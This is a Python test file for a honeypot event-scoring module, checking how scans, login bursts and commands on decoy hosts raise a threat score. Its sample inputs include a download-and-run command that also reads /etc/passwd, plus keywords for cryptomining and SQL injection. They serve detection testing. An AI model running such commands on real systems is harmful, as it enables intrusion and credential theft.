from datetime import datetime, timedelta, timezone

from cerberus.models import Event
from cerberus.scoring import level_for, score_events

T0 = datetime(2026, 11, 23, 10, 0, tzinfo=timezone.utc)


def E(action="connect", payload="", decoy=1, secs=0):
    return Event(action=action, payload=payload, decoy_id=decoy, ts=T0 + timedelta(seconds=secs))


def test_empty_is_zero():
    assert score_events([]).score == 0


def test_lone_connect_is_low():
    r = score_events([E("connect")])
    assert r.score == 8 and r.level == "low"


def test_action_severity_is_ordered():
    s = lambda a: score_events([E(a)]).score
    assert s("scan") < s("connect") < s("login_attempt") < s("command")


def test_bruteforce_burst_raises_score():
    burst = [E("login_attempt", "root:pw%d" % i, secs=i) for i in range(12)]
    r = score_events(burst)
    assert r.score == 25 + 20            # login_attempt + 12 événements en 5 min
    assert any("12 événements" in x for x in r.reasons)


def test_slow_attempts_outside_window_do_not_count_as_burst():
    slow = [E("login_attempt", secs=i * 3600) for i in range(12)]   # 1 par heure
    assert score_events(slow).score == 25   # aucun bonus de répétition


def test_diversity_two_then_three_decoys():
    # événements espacés de 10 min : on isole le critère de diversité (pas de bonus de répétition)
    spaced = lambda n: [E(decoy=i + 1, secs=i * 600) for i in range(n)]
    assert score_events(spaced(2)).score == 8 + 10
    assert score_events(spaced(3)).score == 8 + 20


def test_malicious_command_is_high():
    r = score_events([E("command", "wget http://x.sh; chmod +x x.sh; cat /etc/passwd")])
    assert r.level == "high"
    assert r.score == 30 + 25            # command + 3 familles, plafonné à 25


def test_moderate_bruteforce_is_medium_but_sustained_is_high():
    # 12 tentatives en 5 min : à surveiller (45). 30 ou plus : sur un leurre, c'est hostile -> blocage (50).
    moderate = [E("login_attempt", "root:pw%d" % i, secs=i) for i in range(12)]
    sustained = [E("login_attempt", "root:pw%d" % i, secs=i) for i in range(30)]
    assert (score_events(moderate).score, score_events(moderate).level) == (45, "medium")
    assert (score_events(sustained).score, score_events(sustained).level) == (50, "high")


def test_repeating_same_keyword_counts_once():
    once = score_events([E("command", "wget a")]).score
    many = score_events([E("command", "wget a")] * 50).score
    # 50 événements identiques ajoutent de la répétition, mais pas de "contenu" en plus
    assert many - once == 25             # uniquement le palier répétition (>= 30 événements)


def test_score_is_capped_at_100():
    evs = [E("command", "wget chmod /etc/passwd xmrig union select", decoy=i % 5, secs=i) for i in range(60)]
    assert score_events(evs).score == 100


def test_reasons_explain_the_score():
    r = score_events([E("command", "wget x", decoy=1), E("scan", decoy=2)])
    assert len(r.reasons) >= 3 and all(isinstance(x, str) for x in r.reasons)


def test_levels():
    assert (level_for(0), level_for(29), level_for(30), level_for(49), level_for(50)) == \
        ("low", "low", "medium", "medium", "high")
